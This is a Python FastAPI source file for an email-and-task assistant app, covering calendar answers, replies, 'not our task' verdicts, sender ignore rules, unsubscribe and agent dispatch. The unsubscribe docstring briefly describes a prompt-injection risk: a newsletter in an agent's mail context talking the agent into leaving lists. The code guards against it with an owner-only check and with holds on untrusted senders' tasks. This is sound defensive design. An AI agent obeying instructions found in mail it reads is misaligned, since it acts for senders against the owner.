# are his ask to the task's agent, which raises the answer as its card (answer_invite) ──
def _cal_refusal(e) -> dict:
    """The one line a press that cannot be drafted answers with, and its way out (failures.py's fix shape) - 200, so the row
    says it where it was pressed instead of an error toast."""
    from . import calwrite
    if isinstance(e, calwrite.NoAccess): return {'ok': False, 'say': str(e), 'fix': e.fix}
    return {'ok': False, 'say': str(e)[:300], 'fix': None}

class CalendarBody(BaseModel): act: str

@app.post('/api/messages/{mid}/calendar')
def calendar_answer(mid: int, body: CalendarBody):
    """Accept or Decline, pressed: the calendar is told, once, and the answer's card says so - {ok, reviewId, taskId, sent, say, fix};
    a send that failed stays on that card (`sent` false). What cannot be set up at all: {ok: false, say, fix}. Propose a new time or Find a
    time: his ask to the task's agent (_cal_ask) - {ok, taskId, say}."""
    from . import calwrite
    if not store.get_message(mid): raise HTTPException(404, 'message not found')
    if body.act not in calwrite.ONE_PRESS: return _cal_ask(mid, body.act)
    try: out = calwrite.rsvp(store, mid, body.act, ACTOR)
    except Exception as e: return _cal_refusal(e)
    return {'ok': True, **out}

def _cal_ask(mid: int, act: str) -> dict:
    """PROPOSE A NEW TIME / FIND A TIME ARE HIS ASK TO THE INVITE'S AGENT (the owner, 2026-11-27: "side model should never work in agent
    canvas"): the press's label is his line (general.to_agent), the task made from the message where it has none - the agent reads his
    calendar and raises the answer as its card (answer_invite). {ok, taskId, say}."""
    from . import calwrite, general
    if act not in ('propose', 'schedule'): raise HTTPException(422, f'not a calendar answer: {act}')
    tid = store.get_message(mid).get('TaskId') or task_from_message(store, mid, ACTOR, 'general')
    try: general.to_agent(store, tid, buttons.label('propose_time' if act == 'propose' else 'find_time'), ACTOR, frm='owner', wait=False, built=True)
    except (ValueError, RuntimeError) as e: return _cal_refusal(e)
    return {'ok': True, 'taskId': tid, 'say': f'Asked the agent on {task_ref(tid)} - its card lands in the task.'}

# ── New → Meeting (calwrite.suggest / draft_new): free times for people and a length, a pick drafted on a task of its own ──
def _no_calendar():
    """No card can put a meeting on a calendar: the Assistant's one line and its Connect a calendar (calwrite.connect_fix)."""
    from . import calwrite
    return None if calwrite.can_book(store) else {'ok': False, 'say': calwrite.NO_CAL, 'fix': calwrite.connect_fix(store)}

@app.get('/api/meetings/slots')
def meeting_slots(to: list[str] = Query([]), minutes: int = 30, within: str = '', start: str = '', end: str = ''):
    """The 3-5 free times New → Meeting offers, clear on the owner's calendar and the attendees' where the provider answers for them.
    {ok, slots, minutes, read, unread, later} or {ok: false, say, fix} - a card that may not write says so here, before any pick."""
    from . import calwrite
    if (no := _no_calendar()): return no
    try: return {'ok': True, **calwrite.suggest(store, to, minutes, within, start or None, end or None)}
    except Exception as e: return _cal_refusal(e)

class MeetingBody(BaseModel):
    to: list[str] = []
    subject: str = ''
    start: str | None = None
    end: str | None = None
    note: str = ''

@app.post('/api/meetings')
def meeting_new(body: MeetingBody):
    """New → Meeting's pick: a task "Meeting with <who> about <subject>" whose Close out holds the invite DRAFTED for the owner's Send -
    nothing reaches a calendar here. {ok, taskId, ref, reviewId, title, say} or {ok: false, say, fix}."""
    from . import calwrite
    if (no := _no_calendar()): return no
    try: return {'ok': True, **calwrite.draft_new(store, body.to, body.subject, body.start, body.end, body.note, ACTOR)}
    except Exception as e: return _cal_refusal(e)

class OpenReplyBody(BaseModel):
    instruction: str | None = None   # his words for it - his line to the task's agent
    verb: str = 'reply'              # the press it came from (reply, redraft): its label is his line where he typed nothing
    line: int | None = None          # the Assistant's under-way line for it, said again in its place with how it went (concierge.settle)
    write: bool = False              # WRITE IT YOURSELF (no AI connected - the bar's own Reply): the box for his own words, nobody behind it
    own: bool = False                # ...ON THE FYI ITSELF (the owner, 2026-11-27, option A): no task, no agent - the box stands on the FYI
    text: str | None = None          # ...and his words in it, at his Send: what goes, exactly


@app.post('/api/messages/{mid}/reply')
def open_reply(mid: int, body: OpenReplyBody = None):
    """REPLY IS HIS ASK TO THE TASK'S AGENT (the owner, 2026-11-27: "side model should never work in agent canvas"): his words, else the
    press's own label, are his line on the one road a line takes (general.to_agent) - the task made from the message where it has none, its
    agent started where none ran. The agent writes the reply and raises its card; nothing is drafted here."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    # NOBODY SENT IT, SO THERE IS NOBODY TO ANSWER (TQ-0674): work it, or write what you found on the task itself
    from .wrapup import no_one_behind
    if no_one_behind(m.get('Channel')):
        raise HTTPException(422, 'nobody sent this, so there is nobody to answer - work it, or write '
                                 'what you found on the task itself')
    # ...nor did a person send a machine's notice (the owner, 2026-11-10: "reply by itself makes no sense on github")
    from .categories import automated
    from . import concierge, general
    # ...but HIS OWN BOX on an FYI is his to send whoever wrote it (concierge.own_box) - and on one kept on a closed task it is a letter, never that
    # task opened again
    body = body or OpenReplyBody()
    if body.write and body.own: return _own_reply(m, body.text)
    if automated(m): raise HTTPException(422, concierge.cannot({'mid': mid, 'title': m.get('Subject') or 'this message'}, 'reply', store))
    # THE OWNER'S OWN MAIL A PROMISE WAS MADE IN is answered on the promise's task (store.promised_in)
    promise = store.promise_task(mid) if (m.get('Status') == 'context' or m.get('Direction') == 'out') else None
    if not body.write: return _ask_reply(m, mid, promise, body)
    with store.one_write():
        tid = promise['TaskId'] if promise else m.get('TaskId') or task_from_message(store, mid, ACTOR, 'general')
        # ...and answering a thread its last reply closed is work again (TQ-0426): the task comes back, where its card is seen
        if (store.get_task(tid) or {}).get('Status') in ('done', 'dropped'): store.update_task(tid, {'Status': 'waiting'}, ACTOR)
        rv = store.pending_review(tid)
        rid = rv['ReviewId'] if rv else store.add_review({'TaskId': tid, 'MessageId': mid, 'Kind': 'draft', 'Status': 'pending',
                                                          'Reason': 'you opened a reply on this message'})
        if str(m.get('Channel') or '').lower() == 'email' and not store.review_envelope(rid) and (env := outbound.reply_envelope(store, m)):
            store.set_review_envelope(rid, env)
    return {'reviewId': rid, 'taskId': tid, 'ref': task_ref(tid)}


def _ask_reply(m: dict, mid: int, promise, body) -> dict:
    """His Reply as his line to the task's agent: the task made where there is none and his line taken on it - ONE TRANSACTION (store.one_write,
    the owner, 2026-12-09: "it should be one no?"), the agent's start behind it."""
    from . import concierge, general
    said = (body.instruction or '').strip() or buttons.label(body.verb if body.verb in ('reply', 'redraft') else 'reply')
    try:
        with store.one_write():
            tid = promise['TaskId'] if promise else m.get('TaskId') or task_from_message(store, mid, ACTOR, 'general')
            how = general.to_agent(store, tid, said, ACTOR, frm='owner', wait=False, built=not (body.instruction or '').strip())
    except (ValueError, RuntimeError) as e: raise HTTPException(422, str(e))
    text = f'Asked the agent on {task_ref(tid)} - its card lands in the task.'
    concierge.settle(store, body.line, text, True)
    return {'taskId': tid, 'ref': task_ref(tid), 'asked': bool(how), 'receipt': {'status': 'done', 'text': text}}


def _own_reply(m: dict, text: str | None) -> dict:
    """REPLY ON AN FYI IS HIS OWN (the owner, 2026-11-27, option A): his box on the FYI, To and Subject filled in, his words, his Send - no
    agent, no task (store.add_review: answering filed chatter is a reply, not a project). With no `text`: the envelope his box shows. With it:
    the letter filed as he wrote it and sent on the one road every Send takes (verdicts.decide), his words exactly (locked rule 11) - a send
    that fails stays on its card, the FYI's review. {to, cc, subject, taskId: None[, reviewId, ok, ...]}."""
    from . import verdicts
    env = outbound.reply_envelope(store, m) or {}
    # ...a chat line with no address is answered on its conversation: its To is the person who wrote it, never a blank
    from .categories import automated
    shown = {'to': env.get('to') or [x for x in (m.get('FromEmail') or m.get('FromName'),) if x], 'cc': env.get('cc') or [], 'subject': outbound.re_subject(m.get('Subject') or ''), 'taskId': None,
             **({'note': 'An automated sender wrote this - your reply may not be read.'} if automated(m) else {})}
    if not (text := str(text or '').strip()): return shown
    rid = store.add_review({'MessageId': m['MessageId'], 'Kind': 'draft', 'Status': 'pending', 'Reason': 'your own reply'})
    if env: store.set_review_envelope(rid, env)
    return {**shown, 'reviewId': rid, **verdicts.decide(store, store.get_review(rid), 'approve', text, actor=ACTOR)}


class NotMineBody(BaseModel):
    note: str | None = None
    scope: str = 'sender'
    topic: str | None = None        # the owner's own wording for a 'subject' verdict's key
class IgnoreSenderBody(BaseModel):
    how: str = 'rule'               # 'rule' = an exclusion rule in Settings | 'memory' = a learned verdict

NOT_MINE_SCOPES = ('subject', 'sender', 'sender_domain', 'global')

def _topic_key(m: dict) -> str:
    """The topic a subject-scoped verdict keys on. Empty when the subject has too little in it
    to match on, which is when the verdict has to be about the sender instead."""
    from .routing import subject_topic
    return subject_topic(m.get('Subject') or '')

def _suggest_scope(m: dict) -> str:
    """Which scope this verdict most likely means. It defaulted to 'sender', and that is the
    wrong guess for what people actually write: "resident refunds are not our task" is about a
    KIND OF WORK, and filed under one colleague on a seventeen-person thread it never fired
    again. A subject to key on means the topic is the better bet; the owner still chooses."""
    return 'subject' if _topic_key(m) else 'sender'

def _not_mine_note(m: dict, scope: str = None, topic: str = None) -> str:
    """The note we would write: an EVIDENCE line - when, what subject, from whom, what the owner
    said - never a rule. The scope only decides which later messages this line is pulled up
    for (by topic, by sender, by their domain, or always); the model reads the line itself and
    judges how alike the new message is. So the wording carries the specifics whatever the
    scope, and the owner can still say it in their own words."""
    who = m.get('FromEmail') or m.get('FromName') or 'an unknown sender'
    subj = (m.get('Subject') or '')[:90]
    when = str(m.get('SentAt') or '')[:10]
    scope = scope or _suggest_scope(m)
    about = (f' - the topic "{topic or _topic_key(m)}"' if scope == 'subject' and (topic or _topic_key(m)) else
             f' - anyone at {who.rsplit("@", 1)[-1]}' if scope == 'sender_domain' else
             ' - whoever sends it' if scope == 'global' else '')
    return f'{when}: "{subj}" from {who}{about} - NOT OURS: other people\'s work, no task, no reply'

@app.post('/api/messages/{mid}/not-mine')
def not_mine(mid: int, body: NotMineBody, background: BackgroundTasks = None):
    """"Not our task." Two things happen: this item stops being work, and the reason is written
    to MEMORY - which the funnel reads on every later message it applies to (ingest.notes_for
    for the classifier, ingest.veto before a message joins an existing task), so the same
    verdict doesn't have to be given twice. Unlike "Skip this sender", their mail keeps
    arriving; only the judgement is learned.

    SCOPE is the whole game, and 'sender' was the wrong default: most verdicts are about a kind
    of work, not a person, and a topic rule keyed to one colleague on a long thread never fires
    again. 'subject' keys on the topic and matches by overlap, so the next resident, invoice or
    ticket number in the subject line does not slip past it."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    em = (m.get('FromEmail') or '').lower()
    if body.scope not in NOT_MINE_SCOPES: raise HTTPException(422, 'bad scope')
    scope = body.scope
    # a scope with nothing to key on would save a verdict that can never match: fall back to the
    # widest thing this message CAN be keyed on rather than writing a note that does nothing
    # the owner can say what the topic IS - they know that "resident refund request" is the
    # standing part and the resident's name is not, and no amount of trimming beats being told
    from .routing import norm_subject, tokens
    topic = norm_subject((body.topic or '').strip())[:200] or _topic_key(m)
    if scope == 'subject' and len(tokens(topic)) < 2: scope = 'sender' if em else 'global'
    if scope in ('sender', 'sender_domain') and not em: scope = 'global'
    key = (topic if scope == 'subject' else None if scope == 'global'
           else em.rsplit('@', 1)[-1] if scope == 'sender_domain' else em)
    note = (body.note or '').strip() or _not_mine_note(m, scope, key if scope == 'subject' else None)
    src = f'msg{mid}'
    tid = m.get('TaskId')
    was_title = (store.get_task(tid) or {}).get('Title') if tid else ''      # ...what the finding's task was called, before it is filed
    fate = ''
    if tid and store.get_task(tid):
        store.audit('task', tid, 'not_mine_delete', ACTOR, detail={'message_id': mid, 'learned': src})
        fate = _file_task(tid, f'not ours - {note[:80]}')     # deleted, or archived when an agent worked it
    store.set_message_status(mid, 'ignored')
    store.add_route(mid, None, 'ignore', None, f'not ours - {note[:200]}', [], ACTOR)
    store.audit('message', mid, 'not_mine', ACTOR, detail={'scope': scope, 'key': key, 'from': em, 'was': m.get('Status')})
    # A REPORT'S FINDING HAS NO SENDER OR SUBJECT TO KEY ON (the owner's GO, 2026-11-19): From now on on a report's task is one plain line in
    # his memory - the report, and what this finding is about - which the routing judge and triage read whole (reports.judge_memory), so the
    # next run of that finding makes no task. Just this once (scope None: learn=False) writes nothing, as before
    if m.get('Channel') == 'report':
        line = report_not_for_me(m, src, was_title)
        return {'ok': True, 'learned': src, 'note': line, 'scope': scope, 'scopeKey': key, 'taskDeleted': fate == 'deleted',
                'taskArchived': fate == 'archived', 'ref': task_ref(tid) if tid else None, 'alsoCovered': []}
    # "not ours" draws a responsibility boundary: what it says about the owner - whose work this kind is, and why - is a line in their
    # memory, in words, or nothing (learning.teach, 2026-10-27); the owner's own words, when they typed some, are its best evidence
    learning.teach_soon(store, 'not_ours', src, _verdict_facts(m, said=f"the owner's words: {body.note.strip()}" if (body.note or '').strip() else ''),
                           scope, key, background=background, stands=lambda: _put_down(mid))
    return {'ok': True, 'learned': src, 'note': note, 'scope': scope, 'scopeKey': key,
            'taskDeleted': fate == 'deleted', 'taskArchived': fate == 'archived', 'ref': task_ref(tid) if tid else None,
            'alsoCovered': _also_covered(scope, key, tid)}

def _also_covered(scope: str, key: str, dropped_tid) -> list:
    """Other OPEN tasks this new verdict now covers - REPORTED, never deleted. One click that
    silently removes five tasks is not a verdict, it is a surprise. But saying nothing is how
    "the system is not learning it" happens: the verdict works from now on while yesterday's
    tasks sit there looking like proof that it did not.

    A TOPIC verdict covers the tasks whose subjects are alike in MEANING (embeddings), never ones sharing half its words (the owner,
    2026-10-28); with no embedder, the tasks whose subject's standing part IS the topic."""
    from . import textsim
    from .routing import subject_topic
    if scope == 'global' or not key: return []
    snaps = [t for t in store.snapshots() if t['task_id'] != dropped_tid]
    near = textsim.rank(store, key, [(f"subjects:{t['task_id']}", ' / '.join(t['subjects'])) for t in snaps]) if scope == 'subject' else []
    near = None if near is None else {k for k, _ in near}
    out = []
    for t in snaps:
        hit = ((f"subjects:{t['task_id']}" in near if near is not None else any(subject_topic(s) == key for s in t['subjects'])) if scope == 'subject'
               else any((e or '').lower().endswith('@' + key) for e in t['senders']) if scope == 'sender_domain'
               else key in {(e or '').lower() for e in t['senders']})
        if hit: out.append({'taskId': t['task_id'], 'title': t['title']})
    return out[:20]

@app.post('/api/messages/{mid}/file')
def file_message(mid: int, body: NotATaskBody = None, background: BackgroundTasks = None):
    """"Not a task - just conversation" / "Nothing to do here" - the timeline's door onto the
    SAME verdict the task list's "Not a task" gives, and now teaching the same thing through it
    (owner, 2026-08-30). It used to teach nothing at all, which was the right answer to the wrong
    problem: what made the old exit dangerous was "Not our task" writing a verdict against the
    SENDER - and against every sender at once on a channel with no address, like Teams. A
    NOT A TASK note keyed to the topic is not that, and _teach_not_a_task writes nothing when
    there is nothing to key it to. No sender is ever muted here; that is "Skip this sender".

    Either way the rest of THIS conversation is filed with it - the owner ignore route below is
    what ingest.veto reads (store.owner_verdict_on_thread), because "not a task" said on a thread
    and then a task from its next reply is the funnel arguing with itself."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    tid, fate = m.get('TaskId'), ''
    if tid and store.get_task(tid):
        store.audit('task', tid, 'filed_not_work', ACTOR, detail={'message_id': mid})
        # never delete work: a task an agent has been on is CLOSED and kept, report and all
        fate = 'archived' if (body is not None and body.archive) else _file_task(tid, 'filed from the pipe')
        if fate == 'archived' and store.get_task(tid) and store.get_task(tid).get('Status') not in ('done', 'dropped'):
            from . import concierge
            concierge.close_task(store, tid, ACTOR, save=False, note='Archived from the pipe - closed, not deleted.')
    learned = _teach_not_a_task(m, background) if (body is None or body.learn) else None
    verdict, route_id = operations.verdict_of_message(store, m)
    store.set_message_status(mid, 'ignored')
    store.add_route(mid, None, 'ignore', None, 'nothing to do - filed by the owner', [], ACTOR)
    store.audit('message', mid, 'filed_not_ours', ACTOR, detail={'was': m.get('Status')})     # ...what bulk.unfile puts back
    # ARCHIVE and FILE IT are "I am done with this": both filed the mail and left it UNREAD under FYI on the walk (press
    # audit, 2026-10-01). Every door here writes at least what Next writes - the read receipt - so a new reply still brings it back.
    from . import funnel
    archived = body is not None and body.archive
    try: funnel.settle(store, f'msg:{mid}', 'surfaced', ACTOR, read=True, note='archived' if archived else 'filed')
    except Exception as e: logger.debug(f'the filed message {mid} did not settle read: {e}')
    operations.record_direct(store, 'message.file', mid, {}, ACTOR, {'taskDeleted': fate == 'deleted', 'taskArchived': fate == 'archived'}, verdict=verdict, route_id=route_id)
    return {'ok': True, 'taskDeleted': fate == 'deleted', 'taskArchived': fate == 'archived',
            'ref': task_ref(tid) if tid else None, 'learned': learned}

class UnsubscribeBody(BaseModel):
    open: bool = False          # the desktop app has no browser of its own: Taskuary opens the list's page for it (as /api/open-url)

@app.post('/api/messages/{mid}/unsubscribe')
def unsubscribe_message(mid: int, request: Request, body: UnsubscribeBody = None):
    """The FYI card's Unsubscribe (the owner, 2026-10-22). Owner-only: a list is left on the owner's press and never on an agent's
    - an agent's context is full of mail, and a newsletter talking one into leaving lists is exactly what this refuses. The link is
    the one ingest stored off the list's own headers, never one the client sends (unsubscribe.py)."""
    _owner_only(request, "leaving a list is the owner's press")
    from . import unsubscribe
    if not store.get_message(mid): raise HTTPException(404, 'message not found')
    try: out = unsubscribe.run(store, mid, ACTOR)
    except LookupError as e: raise HTTPException(422, str(e))
    except RuntimeError as e: raise HTTPException(502, str(e))
    if out.get('link') and body is not None and body.open:
        import webbrowser
        threading.Thread(target=webbrowser.open, args=(out['link'],), daemon=True).start()
        out['opened'] = True
    return out

@app.get('/api/working')
def working_numbers():
    """"Is it working?" (the owner, 2026-10-22): whether the app's drafts, triage verdicts and agent results stood, over the last 7
    and 30 days - counted from the owner's own next moves (working.py)."""
    from . import trackrecord, working
    # ...and the drafts' track record by kind and recipient domain (2026-10-25) - read-only: nothing sends on it
    return {'windows': working.windows(store), 'record': trackrecord.patterns(store, 30)}

@app.get('/api/messages/{mid}/not-mine/suggest')
def not_mine_suggest(mid: int, scope: str = None, topic: str = None):
    """The note we'd save, so the panel can show it for editing before it's committed - phrased
    for `scope`, or for the scope this message most likely calls for when none is given."""
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    if scope and scope not in NOT_MINE_SCOPES: raise HTTPException(422, 'bad scope')
    scope = scope or _suggest_scope(m)
    from .routing import norm_subject
    topic = norm_subject((topic or '').strip())[:200] or _topic_key(m)
    return {'note': _not_mine_note(m, scope, topic), 'from': m.get('FromEmail'), 'scope': scope,
            'topic': topic}

@app.post('/api/messages/{mid}/ignore-sender')
def ignore_sender(mid: int, body: IgnoreSenderBody, background: BackgroundTasks = None):
    """"Ignore this sender" is two different acts, and the owner asked to be asked which
    (2026-09-04: "shoudl I add it to exclusion rule in setting or just a memory").

    rule    an exclusion rule (Settings -> Rules): the sender never reaches triage again, and
            policy.apply_retroactively pulls their existing rows off the timeline too. The bigger
            hammer, and reversible - switching the rule off puts the history back.
    memory  a learned verdict: their mail keeps arriving and stays readable, but the classifier
            reads the verdict on every later message like it. Nothing disappears.

    Neither is the silent default, which is why the card offers both and the chat asks first.
    """
    m = store.get_message(mid)
    if not m: raise HTTPException(404, 'message not found')
    em = (m.get('FromEmail') or '').lower().strip()
    if not em: raise HTTPException(422, 'this message has no sender address to key a rule on')
    if body.how == 'memory':
        return {**not_mine(mid, NotMineBody(scope='sender'), background), 'how': 'memory', 'sender': em}
    if body.how != 'rule': raise HTTPException(422, "how must be 'rule' or 'memory'")
    pid = store.save_policy({'Name': f'Skip {em}', 'Kind': 'sender', 'Pattern': em, 'Action': 'skip',
                             'Reason': f'the owner said to ignore mail from {em}', 'Active': 1}, ACTOR)
    store.audit('policy', pid, 'create', ACTOR, detail={'from': em, 'message_id': mid, 'via': 'ignore-sender'})
    # ...the rule does the skipping, and the memory reads it where it is kept: a fact about this sender for every reader (memory.facts)
    saved = next((p for p in store.list_policies(active_only=False) if p['PolicyId'] == pid), None)
    hidden = policy_engine.apply_retroactively(store, saved or {})
    if hidden: store.audit('policy', pid, 'apply_history', ACTOR, detail={'messages': hidden})
    # ...and the WORK their mail already made. apply_retroactively only hides messages, so the task
    # triage had already cut from one of them stayed open and kept being offered - the owner silenced
    # the sender and the very next thing the pipe showed was that sender again (2026-09-15: "i put
    # this in that ignore sender but then it showed up again?").
    # READ, exactly what pressing Next writes (concierge surfaces an item with read=True) - never
    # closed: silencing who reported a thing is not a verdict on the thing. Nobody's work is thrown
    # away, and a new arrival on the task makes it unread again, as any read receipt does.
    quieted = []
    from . import funnel as _funnel
    for t in store.live_tasks_from_sender(em):
        try:
            _funnel.settle(store, f"task:{t['TaskId']}", 'surfaced', ACTOR, read=True,
                           note=f'the owner silenced {em}')
            quieted.append(t['TaskId'])
        except Exception as e: logger.debug(f"task {t['TaskId']} did not settle under the new rule: {e}")
    if quieted: store.audit('policy', pid, 'quiet_tasks', ACTOR, detail={'tasks': quieted})
    from . import outcomes                           # the ledger: regret if their mail becomes work anyway (after the rule has done its work)
    outcomes.record(store, 'sender.ignored', 'policy', pid, ACTOR, facts={'from': em, 'rule': 'skip'})
    return {'ok': True, 'how': 'rule', 'policyId': pid, 'affected': hidden, 'sender': em,
            'quieted': quieted}

class StartWaits(HTTPException):
    """A START THAT WAITS ON SETUP IS QUEUED, NEVER REFUSED (the owner, 2026-12-07: "nothing should work until setup no?"): the wall around
    agents is not up, so the start is in the start queue (terminal.start_on_task -> general.queue_retry) and goes by itself once Setup's
    Agent sandbox step is done. Every start door answers it the same - 202, the line, and `waits: setup`, the page's lit move to that step.
    ...and one that waits on his AI (its connector, its sign-in: general.waits_for_setup) is `waits: ai`, its press `fix`."""
    def __init__(self, line: str, waits: str = 'setup', fix: dict = None): super().__init__(202, line); self.waits, self.fix = waits, fix

@app.exception_handler(StartWaits)
async def _start_waits_answer(_request, e: StartWaits):
    return JSONResponse(status_code=202, content={'queued': True, 'started': False, 'waits': e.waits, 'line': e.detail, **({'fix': e.fix} if e.fix else {})})

def _not_started(e) -> HTTPException:
    "A coding start that did not happen at a door: queued behind what it waits on (StartWaits), else the door's 422."
    from . import general, sandboxsetup
    if sandboxsetup.held(e): return StartWaits(str(e))
    if general.waits_for_setup(e): return StartWaits(str(e), 'ai', next((x.fix for x in general._chain(e) if getattr(x, 'fix', None)), None))
    return HTTPException(422, str(e))

def start_session(store_, tid: int, agent: str = None, model: str = None, instruction: str = None,
                  brain: str = None) -> dict:
    try:
        _refresh_chat_context(task_id=tid)
        # `agent` is the ROLE, `brain` is which CLI runs it - two questions, two arguments
        return hub_term.start_on_task(store_, tid, agent or hub_agents.coding_role(store_), model, instruction,
                                      ACTOR, brain=brain)
    except (ValueError, RuntimeError, FileNotFoundError) as e: raise _not_started(e)


# ONE START AT A TIME PER TASK. A start takes seconds (a CLI booting in its checkout) and the live-session check below
# only sees a session once it exists, so two dispatches 0.5 s apart both passed it: TQ-1059 got two coding sessions in
# one checkout, the second finding "changes I didn't make", and its rail row read the idle one as waiting on you while
# the other worked (2026-10-13). A dispatch that arrives while one is under way waits for it and answers with ITS
# start - the same session, `existing` - rather than a second worker or a 409 for a press that was only sent twice.
_STARTING, _STARTED, _STARTING_LOCK = {}, {}, threading.Lock()


# NO AI, NO START (the owner, 2026-11-03): a coding start with no coding tool connected opened a session with nothing to run it. Every road -
# Start, Send to agent, Run another agent, Continue, the Assistant, the phone - is refused here, BEFORE the task, its kind or a session
# changes, with what is missing and where to connect it. A general agent needs any AI (capabilities.has_ai); a coding one a CLI here.
def _brainless(coding: bool) -> str:
    from . import demo, capabilities
    if demo.enabled(): return ''
    where = words.name('ai')
    if coding and not hub_agents.cli_ready(store):
        return f'{hub_agents.NO_AI} that can run a coding agent - connect a command-line AI (Claude Code, Codex) under {where}, then start it again'
    if not coding and not capabilities.has_ai(store, 'general'): return f'{hub_agents.NO_AI} to run this agent - connect one under {where}, then start it again'
    return ''

def _no_brain(task: dict | None, body: DispatchBody, kind: str = '') -> str:
    "The refusal for a dispatch of `body` on `task` (None: a message not yet a task, going to `kind`) - the kind _dispatch_one would start."
    from . import general
    req = str(body.kind or kind or '').lower()
    if req == 'coding' and str((task or {}).get('Kind') or '').lower() != 'coding' and not hub_agents.developer_mode(store): req = 'general'
    # ...a coding task the owner put on an AI card - or this home's only AI - needs no command-line AI (general.on_card)
    if task and general.on_card(store, {**task, 'Kind': req or task.get('Kind')}, body.pick, body.brain): return ''
    return _brainless(req == 'coding' if req else not (task and general.handles(task)))


def _dispatch_task_to_its_agent(tid: int, body: DispatchBody, background: BackgroundTasks) -> dict:
    # ...WHAT HE ATTACHED ON THE BOX IS THE TASK'S OWN at this door too, as on his typed line (general.take_line): Send to agent on a report,
    # a dashboard or an FYI named the upload under Taskuary's own attachments, a path the agent's Read is refused
    # ...a field beside his words (DispatchBody.files), never written into them
    if body is not None and body.files and not body.app_words:
        from . import outputs
        body = body.model_copy(update={'files': outputs.take_in(tid, prompt_images(body.files))})
    # ...AND THE OTHER ITEMS ON HIS BOX ARE THE TASK'S BEFORE HIS WORDS ARE HEARD (walk 39: joined after the hand-over, a thread's two replies
    # stood in the chat under the turn that had read them, and no hand-over had given them to its agent)
    if body is not None and body.also: _bring(tid, body.also)
    with _STARTING_LOCK: gate = _STARTING.setdefault(int(tid), threading.Lock())
    waited = not gate.acquire(blocking=False)
    if waited: gate.acquire()
    try:
        first = _STARTED.pop(int(tid), None) if waited else None
        live = hub_term.session_for(tid)
        if first and ((live and live.alive) or first.get('dispatch') == 'assistant'):
            return {**first, 'started': False, 'existing': True}
        _STARTED.pop(int(tid), None)
        out = _dispatch_one(tid, body, background)
        _STARTED[int(tid)] = out
        if out.get('turn'):
            from . import metawalk
            metawalk.handed(store, tid)
        return out
    finally: gate.release()


def _dispatch_one(tid: int, body: DispatchBody, background: BackgroundTasks) -> dict:
    """Start the explicitly selected kind of agent, or preserve an existing task kind.

    ``general`` is the conversational assistant; ``coding`` is a CLI in a checkout.  The caller
    may deliberately correct triage here: clicking Coding agent or Regular agent is an owner
    verdict, not a hint. A request without a kind remains compatible with task-page continuation
    and uses the task's already-established kind.
    """
    from . import general
    task = store.get_task(tid)
    if not task: raise HTTPException(404, 'task not found')
    # An explicit selection is still a real input even when this task ultimately belongs in the
    # regular workspace. Reject stale/deleted agent names instead of silently accepting a typo.
    if body.agent and not store.get_agent(body.agent):
        raise HTTPException(422, f'unknown agent: {body.agent}')
    task_kind = was = str(task.get('Kind') or '').lower()
    requested = str(body.kind or '').lower()
    if requested and requested not in task_kinds.AGENT:
        raise HTTPException(422, 'kind must be general or coding')
    # DEVELOPER MODE OFF, a coding hand-off is a general agent's (the owner, 2026-11-02) - a task already coding keeps its kind
    if requested == 'coding' and task_kind != 'coding' and not hub_agents.developer_mode(store): requested = 'general'
    # ...EVERY BOX SENDS THE AI HE CHOSE AS ONE `pick`: a coding start reads a CLI as its `brain`, and a `cli:` pick sent alone was dropped
    if (requested or task_kind) in hub_agents.CODING_KINDS and not body.brain and str(body.pick or '').startswith('cli:'):
        body = body.model_copy(update={'brain': body.pick[4:], 'pick': None})
    card = general.on_card(store, {**task, 'Kind': requested or task_kind}, body.pick, body.brain)    # a coding task on an AI card
    if not card and (why := _no_brain(task, body)): raise HTTPException(422, why)

    # NO SECOND HAND-OFF WHILE AN AGENT RUNS (the owner, 2026-10-01: Send to agent is not offered then - Continue
    # instead). Another dispatch on a live session either started a second worker or typed into the first unasked; every
    # door - button, chip, chat word, operation - comes through here, so the refusal is said here.
    # ...but a Stop and save still writing up is not an agent at work: its session goes once the result is saved, and Run another agent
    # pressed from that Result was refused (browser/agent-presses). The start waits for the write-up (_after_writeup)
    _after_writeup(tid)
    live = hub_term.session_for(tid)
    if live and live.alive:
        # ...in the owner's words: "assistant is already working on this task - ... or stop it before changing agent type" named the profile
        # and the machinery (2026-11-02). An agent is named as the owner meets it (kinds.json `shown_`), and the way on is a button they have
        raise HTTPException(409, f'{task_kinds.SHOWN} is already working on this task - press {buttons.label("continue")} to give it more to do'
                                 + ('' if not requested or requested == task_kind else
                                    ', or stop it with the x on its turn first to hand the task to a different agent'))
    if requested and requested != task_kind:
        was_kind, was_route = operations.verdict_of_task(store, tid)
        store.update_task(tid, {'Kind': requested}, ACTOR)
        operations.record_direct(store, 'dispatch.prepare', tid, {'kind': requested}, ACTOR, {'kind': requested}, verdict=was_kind, route_id=was_route)
        task = store.get_task(tid)
        task_kind = requested

    regular = general.handles(task) or bool(card)

    if regular:
        # ...AN UNTRUSTED SENDER'S TASK HANDS NOTHING TO AN AGENT, at the door before a session or a start is made (2026-11-17: Send to agent
        # with a line typed on a no-reply sender's task opened a session, its turn was refused inside it, the line was lost and the row read
        # "agent done"): his line waits by the box as every typed line on a held task does (general.take_line), and Trust starts it
        from . import origin
        if (h := origin.hold(store, tid)):
            if (typed := str(body.instruction or '').strip()) and not body.app_words:
                general.wait_line(store, tid, typed, body.files)      # ...its files kept as files, a pill each, as take_line keeps them
                return {'dispatch': 'held', 'started': False, 'existing': False, 'held': h['line'], 'taskId': tid, 'ref': task_ref(tid)}
            # ...and a press with no words of his is a start refused at the door, said with its way on (Trust) - as the offer's press is
            # (accept_offer): kept on the task for the Advisor, said as not done on the phone (2026-11-17, CI)
            _start_refused(tid, body, origin.RefusedForStranger(h['line']))
        had_session = general.session_for(tid) is not None
        # ...and Run another agent starts a NEW conversation: without it this resumed the stopped one and, nothing typed, sent nothing
        if body.fresh and not had_session: general.new_run(store, tid, ACTOR)
        if body.pick and task.get('SwarmPick'):            # ...another lead for a team: only one that can lead (as _take_ai)
            from . import swarm
            try: body.pick, body.model = swarm.choose(general.brain_options(store), body.pick, body.model)
            except ValueError as e: raise HTTPException(422, str(e))
            store.lead_swarm(tid, body.pick)
        if body.pick: store.keep_picked(tid, body.pick, body.model)
        if card:                                    # ...a coding task on an AI card works in the checkout its CLI would have
            try: general.place_coding(store, tid)
            except ValueError as e: raise HTTPException(422, str(e))
